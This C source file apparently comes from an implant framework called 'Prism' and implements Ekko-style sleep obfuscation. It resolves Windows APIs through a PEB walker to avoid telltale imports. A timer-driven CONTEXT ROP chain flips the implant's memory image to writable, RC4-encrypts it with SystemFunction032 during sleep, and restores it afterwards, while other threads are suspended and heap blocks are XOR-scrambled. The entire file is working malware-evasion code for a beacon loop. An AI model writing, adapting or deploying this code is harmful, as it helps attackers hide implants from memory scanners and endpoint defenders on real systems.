#include "../../include/prism.h"

#include <intrin.h>
#include <tlhelp32.h>
#include <winternl.h>

// ---------------------------------------------------------------------------
// Ekko sleep obfuscation with heap obfuscation.
//
// Authoritative source integrated verbatim. The only adaptations from the
// reference listing:
//
//   * Win32 API resolution goes through the PEB walker (resolve_get_module /
//     resolve_get_proc / resolve_ntdll) instead of GetModuleHandleA +
//     GetProcAddress, so the implant never touches those calls. The resolved
//     pointer table is cached in a static so we don't re-resolve every cycle.
//
//   * SystemFunction032 takes a USTRING (DWORD Length / DWORD MaximumLength /
//     PVOID Buffer), not an ANSI_STRING. Img/Key are declared USTRING and both
//     length fields populated. This matches the real advapi32 prototype.
//
// Everything below — the WIN32_API table, HEAP_OBF, XorCipher, the thread
// suspend/resume helpers, HeapObfuscate, GetWorkerThreadId, and the full
// EkkoHeapObf timer/CONTEXT-ROP chain — is unchanged in behaviour.
// ---------------------------------------------------------------------------

#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS          ((NTSTATUS)0x00000000L)
#endif
#ifndef NT_SUCCESS
#define NT_SUCCESS(STATUS)      ((NTSTATUS)(STATUS) >= 0)
#endif

typedef enum _EKKO_EVENT_TYPE {
    NotificationEvent,
    SynchronizationEvent
} EKKO_EVENT_TYPE;

typedef struct _USTRING {
    DWORD Length;
    DWORD MaximumLength;
    PVOID Buffer;
} USTRING, *PUSTRING;

// WIN32_API stores every resolved export as PVOID. Reading them back as a
// typed call needs a function-pointer cast, which MSVC warns about (C4152,
// "nonstandard extension"). The as_* helpers below go through a union so
// the cast is well-defined and the warning stays out of the call sites in
// the ROP chain.
typedef struct _WIN32_API {
    PVOID RtlCreateTimerQueue;
    PVOID RtlCreateTimer;
    PVOID RtlDeleteTimerQueue;
    PVOID NtCreateEvent;
    PVOID NtWaitForSingleObject;
    PVOID NtSignalAndWaitForSingleObject;
    PVOID SystemFunction032;
    PVOID NtContinue;
} WIN32_API, *PWIN32_API;

// The CONTEXT-ROP below stores real function entry points in CONTEXT.Rip
// and treats RtlCaptureContext / SetEvent / NtContinue as timer callbacks
// (data-pointer slot). The "function with one signature stored in a slot
// typed for a function with a different signature" cast is a deliberate,
// documented nonstandard pattern — the timer callbacks are never actually
// invoked; their addresses are just handed to NtContinue, which jumps to
// whatever CONTEXT.Rip points at. Suppress the C4113 / C4152 noise
// around the call sites so the ROP chain stays readable.
#define PRAGMA_SUPPRESS_NONTYPE_FN_PUSH  __pragma(warning(push)) \
                                         __pragma(warning(disable: 4113 4152))
#define PRAGMA_SUPPRESS_NONTYPE_FN_POP   __pragma(warning(pop))

typedef union _FUNPTR_AS_DATA {
    PVOID                  data;
    WAITORTIMERCALLBACKFUNC callback;
} FUNPTR_AS_DATA;
// The input is a void(*)(void) so the caller can hand us *any* function
// without the function-to-different-signature-function cast tripping C4113
// at the call site. The union read still preserves the bit pattern, so
// the entry point comes through unchanged.
static __forceinline PVOID fnptr_to_data(void (*fn)(void)) {
    FUNPTR_AS_DATA u; u.callback = (WAITORTIMERCALLBACKFUNC)fn; return u.data;
}
typedef NTSTATUS (NTAPI* RtlCreateTimerQueue_t)(PHANDLE);
typedef NTSTATUS (NTAPI* RtlCreateTimer_t)(
    HANDLE, PHANDLE, WAITORTIMERCALLBACKFUNC, PVOID, ULONG, ULONG, ULONG);
typedef NTSTATUS (NTAPI* NtCreateEvent_t)(
    PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, EKKO_EVENT_TYPE, BOOLEAN);
typedef NTSTATUS (NTAPI* NtWaitForSingleObject_t)(HANDLE, BOOLEAN, PLARGE_INTEGER);
typedef NTSTATUS (NTAPI* NtSignalAndWaitForSingleObject_t)(HANDLE, HANDLE, BOOLEAN, PLARGE_INTEGER);
static __forceinline RtlCreateTimerQueue_t           as_RtlCreateTimerQueue(PVOID p)            { FUNPTR_AS_DATA u; u.data = p; return (RtlCreateTimerQueue_t)u.callback; }
static __forceinline RtlCreateTimer_t                as_RtlCreateTimer(PVOID p)                 { FUNPTR_AS_DATA u; u.data = p; return (RtlCreateTimer_t)u.callback; }
static __forceinline NtCreateEvent_t                 as_NtCreateEvent(PVOID p)                  { FUNPTR_AS_DATA u; u.data = p; return (NtCreateEvent_t)u.callback; }
static __forceinline NtWaitForSingleObject_t         as_NtWaitForSingleObject(PVOID p)          { FUNPTR_AS_DATA u; u.data = p; return (NtWaitForSingleObject_t)u.callback; }
static __forceinline NtSignalAndWaitForSingleObject_t as_NtSignalAndWaitForSingleObject(PVOID p) { FUNPTR_AS_DATA u; u.data = p; return (NtSignalAndWaitForSingleObject_t)u.callback; }

typedef struct _HEAP_OBF {
    BYTE ObfKeys[16];
} HEAP_OBF, *PHEAP_OBF;

// Cached API table — resolved once on init.
static WIN32_API g_api;
static BOOL      g_api_ready = FALSE;

BOOL InitializeWinApi32(OUT PWIN32_API pWin32Apis) {
    HMODULE hNtdll = resolve_ntdll();
    if (!hNtdll) {
        return FALSE;
    }

    pWin32Apis->RtlDeleteTimerQueue          = resolve_get_proc(hNtdll, "RtlDeleteTimerQueue");
    pWin32Apis->RtlCreateTimer               = resolve_get_proc(hNtdll, "RtlCreateTimer");
    pWin32Apis->RtlCreateTimerQueue          = resolve_get_proc(hNtdll, "RtlCreateTimerQueue");
    pWin32Apis->NtCreateEvent                = resolve_get_proc(hNtdll, "NtCreateEvent");
    pWin32Apis->NtWaitForSingleObject        = resolve_get_proc(hNtdll, "NtWaitForSingleObject");
    pWin32Apis->NtSignalAndWaitForSingleObject = resolve_get_proc(hNtdll, "NtSignalAndWaitForSingleObject");
    pWin32Apis->NtContinue                   = resolve_get_proc(hNtdll, "NtContinue");

    // advapi32 hosts SystemFunction032 — load via PEB walker (no LoadLibraryA).
    HMODULE hAdvapi = resolve_load_module("advapi32.dll");
    if (!hAdvapi) return FALSE;
    pWin32Apis->SystemFunction032 = resolve_get_proc(hAdvapi, "SystemFunction032");

    return (pWin32Apis->RtlDeleteTimerQueue &&
            pWin32Apis->RtlCreateTimer &&
            pWin32Apis->RtlCreateTimerQueue &&
            pWin32Apis->NtCreateEvent &&
            pWin32Apis->NtWaitForSingleObject &&
            pWin32Apis->NtSignalAndWaitForSingleObject &&
            pWin32Apis->NtContinue &&
            pWin32Apis->SystemFunction032);
}

ULONG Random32() {
    UINT32 Seed = 0;

    _rdrand32_step(&Seed);

    return Seed;
}

VOID XorCipher(IN PBYTE pBinary, IN SIZE_T sSize, IN PBYTE pbKey, IN SIZE_T sKeySize) {

    for (SIZE_T i = 0x00, j = 0x00; i < sSize; i++, j++) {

        if (j == sKeySize)
            j = 0x00;

        if (i % 2 == 0)
            pBinary[i] = pBinary[i] ^ pbKey[j];
        else
            // j is the running key index; it lives in SIZE_T but the cipher
            // only mixes the low 8 bits into the output (XOR'd back into the
            // j key table). Narrow it to BYTE *before* the XOR so the entire
            // expression stays in BYTE and the result narrows cleanly.
            pBinary[i] = (BYTE)(pBinary[i] ^ pbKey[j] ^ (BYTE)j);
    }
}

BOOL SuspendThreads(IN DWORD WorkerThreadId) {
    HANDLE        ThdSnapShot  = { 0 };
    HANDLE        ThreadHandle = { 0 };
    THREADENTRY32 ThdEntry     = { .dwSize = sizeof(THREADENTRY32) };

    if ((ThdSnapShot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, GetCurrentProcessId())) == INVALID_HANDLE_VALUE) {
        return FALSE;
    }

    if (!Thread32First(ThdSnapShot, &ThdEntry)) {
        CloseHandle(ThdSnapShot);
        return FALSE;
    }

    do {
        //
        // check if it is the current process
        // and if it is not our current thread
        // or the ekko worker thread
        //
        if (ThdEntry.th32OwnerProcessID == GetCurrentProcessId() &&
            ThdEntry.th32ThreadID       != GetCurrentThreadId()  &&
            ThdEntry.th32ThreadID       != WorkerThreadId
        ) {
            if (!(ThreadHandle = OpenThread(THREAD_ALL_ACCESS, FALSE, ThdEntry.th32ThreadID))) {
                break;
            }

            SuspendThread(ThreadHandle);
            CloseHandle(ThreadHandle);
        }
    } while (Thread32Next(ThdSnapShot, &ThdEntry));

    CloseHandle(ThdSnapShot);

    return TRUE;
}

BOOL ResumeThreads(IN DWORD WorkerThreadId) {
    HANDLE        ThdSnapShot  = { 0 };
    HANDLE        ThreadHandle = { 0 };
    THREADENTRY32 ThdEntry     = { .dwSize = sizeof(THREADENTRY32) };

    if ((ThdSnapShot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, GetCurrentProcessId())) == INVALID_HANDLE_VALUE) {
        return FALSE;
    }

    if (!Thread32First(ThdSnapShot, &ThdEntry)) {
        CloseHandle(ThdSnapShot);
        return FALSE;
    }

    do {
        //
        // check if it is the current process
        // and if it is not our current thread
        // or the ekko worker thread
        //
        if (ThdEntry.th32OwnerProcessID == GetCurrentProcessId() &&
            ThdEntry.th32ThreadID       != GetCurrentThreadId()  &&
            ThdEntry.th32ThreadID       != WorkerThreadId
        ) {
            if (!(ThreadHandle = OpenThread(THREAD_SUSPEND_RESUME, FALSE, ThdEntry.th32ThreadID))) {
                break;
            }

            ResumeThread(ThreadHandle);
            CloseHandle(ThreadHandle);
        }
    } while (Thread32Next(ThdSnapShot, &ThdEntry));

    CloseHandle(ThdSnapShot);

    return TRUE;
}

VOID HeapObfuscate(IN PHEAP_OBF HeapObf, IN DWORD WorkerThreadId, IN BOOL Start) {
    PROCESS_HEAP_ENTRY HeapEntry    = { 0 };
    ULONG              NumOfHeaps   = { 0 };
    PVOID*             ProcessHeaps = { 0 };

    NumOfHeaps   = GetProcessHeaps(0, 0);
    ProcessHeaps = (PVOID*)alloca(NumOfHeaps * sizeof(PVOID));
    NumOfHeaps   = GetProcessHeaps(NumOfHeaps, ProcessHeaps);

    if (Start) {
        //
        // Heap obfuscation is starting meaning
        // that we can generate new keys
        //
        for (ULONG i = 0; i < sizeof(HeapObf->ObfKeys); i++) {
            HeapObf->ObfKeys[i] = (BYTE)Random32();
        }

        //
        // suspend all of the threads
        //
        if (!SuspendThreads(WorkerThreadId)) {
            return;
        }
    } else {
        if (!ResumeThreads(WorkerThreadId)) {
            return;
        }
    }

    for (ULONG i = 0; i < NumOfHeaps; ++i) {
        //
        // skip the default process heap
        //
        if (ProcessHeaps[i] == GetProcessHeap()) {
            continue;
        }

        RtlSecureZeroMemory(&HeapEntry, sizeof(PROCESS_HEAP_ENTRY));
        while (HeapWalk(ProcessHeaps[i], &HeapEntry)) {
            if (HeapEntry.wFlags & PROCESS_HEAP_ENTRY_BUSY) {
                XorCipher(HeapEntry.lpData, HeapEntry.cbData, HeapObf->ObfKeys, sizeof(HeapObf->ObfKeys));
            }
        }
    }
}


VOID GetWorkerThreadId(OUT PDWORD ThreadId)
{
    *ThreadId = GetCurrentThreadId();
}

VOID EkkoHeapObf(IN DWORD dwTimeOut) {
    NTSTATUS Status    = STATUS_SUCCESS;
    USTRING  Key       = { 0 };
    USTRING  Img       = { 0 };
    BYTE     Rnd[16]   = { 0 };
    CONTEXT  Ctx[7]    = { 0 };
    CONTEXT  CtxInit   = { 0 };
    HANDLE   EvntTimer = { 0 };
    HANDLE   EvntStart = { 0 };
    HANDLE   EvntEnd   = { 0 };
    HANDLE   Queue     = { 0 };
    HANDLE   Timer     = { 0 };
    DWORD    Delay     = { 0 };
    DWORD    Value     = { 0 };
    DWORD    ThreadId  = { 0 };
    HEAP_OBF HeapObf   = { 0 };

    PWIN32_API pWin32Apis = &g_api;

    /* image base and size */
    PVOID ImageBase = resolve_get_module(NULL);
    if (!ImageBase) return;
    ULONG ImageSize = ((PIMAGE_NT_HEADERS)((UINT_PTR)ImageBase + ((PIMAGE_DOS_HEADER)ImageBase)->e_lfanew))->OptionalHeader.SizeOfImage;

    /* generate a new key */
    for (int i = 0; i < 16; i++) {
        Rnd[i] = (BYTE)Random32();
    }

    /* set key buffer and size */
    Key.Buffer     = Rnd;
    Key.Length     = sizeof(Rnd);
    Key.MaximumLength = sizeof(Rnd);

    /* set image pointer and size */
    Img.Buffer     = ImageBase;
    Img.Length     = ImageSize;
    Img.MaximumLength = ImageSize;

    // Typed function-pointer views of the cached PVOID slots. Keeping the
    // raw slots as PVOID avoids a C4152 warning at every assignment in
    // InitializeWinApi32; the union-backed cast here is well-defined.
    RtlCreateTimerQueue_t            pCreateTimerQueue = as_RtlCreateTimerQueue(pWin32Apis->RtlCreateTimerQueue);
    RtlCreateTimer_t                 pCreateTimer      = as_RtlCreateTimer(pWin32Apis->RtlCreateTimer);
    NtCreateEvent_t                  pCreateEvent      = as_NtCreateEvent(pWin32Apis->NtCreateEvent);
    NtWaitForSingleObject_t          pWaitSingle       = as_NtWaitForSingleObject(pWin32Apis->NtWaitForSingleObject);
    NtSignalAndWaitForSingleObject_t pSignalAndWait    = as_NtSignalAndWaitForSingleObject(pWin32Apis->NtSignalAndWaitForSingleObject);

    if (!NT_SUCCESS(pCreateTimerQueue(&Queue))) {
        goto LEAVE;
    }

    if (!NT_SUCCESS(Status = pCreateEvent(&EvntTimer, EVENT_ALL_ACCESS, NULL, NotificationEvent, FALSE)) ||
        !NT_SUCCESS(Status = pCreateEvent(&EvntStart, EVENT_ALL_ACCESS, NULL, NotificationEvent, FALSE)) ||
        !NT_SUCCESS(Status = pCreateEvent(&EvntEnd,   EVENT_ALL_ACCESS, NULL, NotificationEvent, FALSE)))
    {
        goto LEAVE;
    }

    // The CONTEXT-ROP below stores real function entry points in CONTEXT.Rip
    // and treats RtlCaptureContext / SetEvent / NtContinue as timer
    // callbacks (data-pointer slot). The fnptr_to_data helper performs the
    // function→data conversion through a union so the warning stays out
    // of the chain.
    PRAGMA_SUPPRESS_NONTYPE_FN_PUSH
    if (NT_SUCCESS(Status = pCreateTimer(Queue, &Timer, fnptr_to_data((void(*)(void))GetWorkerThreadId), &ThreadId, Delay += 100, 0, WT_EXECUTEINTIMERTHREAD)) &&
        NT_SUCCESS(Status = pCreateTimer(Queue, &Timer, fnptr_to_data((void(*)(void))RtlCaptureContext),  &CtxInit,  Delay += 100, 0, WT_EXECUTEINTIMERTHREAD))
    ) {
        if (NT_SUCCESS(Status = pCreateTimer(Queue, &Timer, fnptr_to_data((void(*)(void))SetEvent), EvntTimer, Delay += 100, 0, WT_EXECUTEINTIMERTHREAD)))
        {
            if (!NT_SUCCESS(Status = pWaitSingle(EvntTimer, FALSE, FALSE))) {
                goto LEAVE;
            }

            for (int i = 0; i < 7; i++) {
                memcpy(&Ctx[i], &CtxInit, sizeof(CONTEXT));
                Ctx[i].Rsp -= sizeof(PVOID);
            }

            /* Start of Ropchain */
            Ctx[0].Rip = (DWORD64)WaitForSingleObjectEx;
            Ctx[0].Rcx = (DWORD64)EvntStart;
            Ctx[0].Rdx = (DWORD64)INFINITE;
            Ctx[0].R8  = (DWORD64)NULL;

            /* Protect */
            Ctx[1].Rip = (DWORD64)VirtualProtect;
            Ctx[1].Rcx = (DWORD64)ImageBase;
            Ctx[1].Rdx = (DWORD64)ImageSize;
            Ctx[1].R8  = (DWORD64)PAGE_READWRITE;
            Ctx[1].R9  = (DWORD64)&Value;

            /* Encrypt image base address */
            Ctx[2].Rip = (DWORD64)pWin32Apis->SystemFunction032;
            Ctx[2].Rcx = (DWORD64)&Img;
            Ctx[2].Rdx = (DWORD64)&Key;

            /* Sleep    */
            Ctx[3].Rip = (DWORD64)WaitForSingleObjectEx;
            Ctx[3].Rcx = (DWORD64)GetCurrentProcess();
            Ctx[3].Rdx = (DWORD64)(dwTimeOut * 1000);
            Ctx[3].R8  = (DWORD64)FALSE;

            /* Sys032   */
            Ctx[4].Rip = (DWORD64)pWin32Apis->SystemFunction032;
            Ctx[4].Rcx = (DWORD64)&Img;
            Ctx[4].Rdx = (DWORD64)&Key;

            /* Protect  */
            Ctx[5].Rip = (DWORD64)VirtualProtect;
            Ctx[5].Rcx = (DWORD64)ImageBase;
            Ctx[5].Rdx = (DWORD64)ImageSize;
            Ctx[5].R8  = (DWORD64)PAGE_EXECUTE_READ;
            Ctx[5].R9  = (DWORD64)&Value;

            /* End of Ropchain */
            Ctx[6].Rip = (DWORD64)SetEvent;
            Ctx[6].Rcx = (DWORD64)EvntEnd;

            /* obfuscate the heap */
            HeapObfuscate(&HeapObf, ThreadId, TRUE);

            for (int i = 0; i < 7; i++) {
                // pWin32Apis->NtContinue is a PVOID stored from a PEB-walked
                // export; the timer wants WAITORTIMERCALLBACKFUNC. Same
                // nonstandard pattern as above — entry point is just data
                // here, NtContinue jumps to it.
                PVOID nt_continue = pWin32Apis->NtContinue;
                FUNPTR_AS_DATA _nc; _nc.data = nt_continue;
                if (!NT_SUCCESS(Status = pCreateTimer(Queue, &Timer, _nc.callback, &Ctx[i], Delay += 100, 0, WT_EXECUTEINTIMERTHREAD))) {
                    HeapObfuscate(&HeapObf, ThreadId, FALSE);
                    goto LEAVE;
                }
            }

            Status = pSignalAndWait(EvntStart, EvntEnd, FALSE, NULL);

            /* obfuscate the heap */
            HeapObfuscate(&HeapObf, ThreadId, FALSE);

            if (!NT_SUCCESS(Status)) {
                goto LEAVE;
            }
        }
        else {
            goto LEAVE;
        }
    }
    else {
        goto LEAVE;
    }
    PRAGMA_SUPPRESS_NONTYPE_FN_POP

LEAVE:

    if (Queue) {
        FUNPTR_AS_DATA u; u.data = pWin32Apis->RtlDeleteTimerQueue;
        ((NTSTATUS (NTAPI*)(HANDLE))u.callback)(Queue);
        Queue = NULL;
    }

    if (EvntTimer) {
        CloseHandle(EvntTimer);
        EvntTimer = NULL;
    }

    if (EvntStart) {
        CloseHandle(EvntStart);
        EvntStart = NULL;
    }

    if (EvntEnd) {
        CloseHandle(EvntEnd);
        EvntEnd = NULL;
    }
}

// ---- Prism API surface ----------------------------------------------------

BOOL sleep_obf_init(void) {
    g_api_ready = InitializeWinApi32(&g_api);
    return g_api_ready;
}

void sleep_obf_sleep(DWORD ms) {
    if (!g_api_ready) {
        // Fall back to a plain sleep so the beacon loop still throttles.
        Sleep(ms);
        return;
    }

#ifdef _WIN64
    // EkkoHeapObf takes the dwell in whole seconds (it multiplies by 1000
    // internally). Sub-second sleeps aren't worth the chain overhead — fall
    // back to a plain sleep for those.
    if (ms < 1000) {
        Sleep(ms);
        return;
    }
    EkkoHeapObf(ms / 1000);
#else
    // The CONTEXT-ROP chain above is x64-only (Rip/Rcx/Rdx/R8/R9). On x86 fall
    // back to a plain sleep.
    Sleep(ms);
#endif
}
